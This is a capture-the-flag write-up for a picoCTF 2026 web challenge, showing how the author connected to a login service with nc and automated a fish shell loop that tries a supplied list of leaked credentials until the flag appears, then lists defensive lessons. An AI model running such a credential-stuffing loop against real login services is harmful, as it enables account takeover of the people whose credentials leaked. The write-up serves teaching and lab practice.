---
title: "picoCTF: Credential Stuffing"
subtitle: "picoCTF 2026 · Web Exploitation"
date: 2026-12-03T09:00:00+01:00
description: "A login service with no rate limit and a prepared list of leaked credentials. I automated the guesses with a small loop and stopped when the flag appeared."
tags: ["picoctf", "ctf", "web", "automation", "authentication"]
aliases: ["/posts/picoctf-credential-stuffing/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | picoCTF 2026 |
| **Category** | Web Exploitation |
| **Skills** | Credential stuffing, shell scripting, rate-limit testing |

## Overview

Credential stuffing is using leaked username and password pairs from one site against another. This challenge gives you the pairs and a login service to test them against.

## Looking at the service

The service accepted a username and password over a connection, line by line. I connected manually first to see the prompt:

```bash
nc <host> <port>
```

It asked for a username, then a password, then either returned an error or a success message.

The challenge also provided a list of credentials. I saved them into `prepared_creds.txt` in pairs.

## Automating the guesses

I wrote a small fish shell loop that reads a username and password pair, sends them to the service, and checks the output:

```fish
while read -l username; and read -l password
    echo "[*] Trying $username:$password"

    begin
        echo $username
        sleep 0.5
        echo $password
    end | nc <host> <port> | grep -iE "picoCTF|success|flag"; and break
end < prepared_creds.txt
```

When the response matched the success pattern, the loop stopped and printed it. The flag was in the success line.

## Why this works

Two things make it possible: valid leaked credentials and no effective protection on the login service.

The service had no rate limit, no lockout and no CAPTCHA. I could try the list at whatever speed I wanted. That is what makes credential stuffing practical for an attacker.

## What I take from it

- If a login endpoint has no rate limit, the problem is not only "weak passwords". Leaked credentials from other sites are enough.
- A small loop with `nc` is often enough. You do not need a framework for a simple login service.
- Real systems need rate limiting, lockout or threat detection, MFA and checks against breached password lists.

## What I'd do differently next time

I would add a check for connection delays and keep the list sorted by likelihood. For a real engagement, I would also confirm the program allows credential testing before running anything.

Challenge: [picoCTF](https://picoctf.org/)
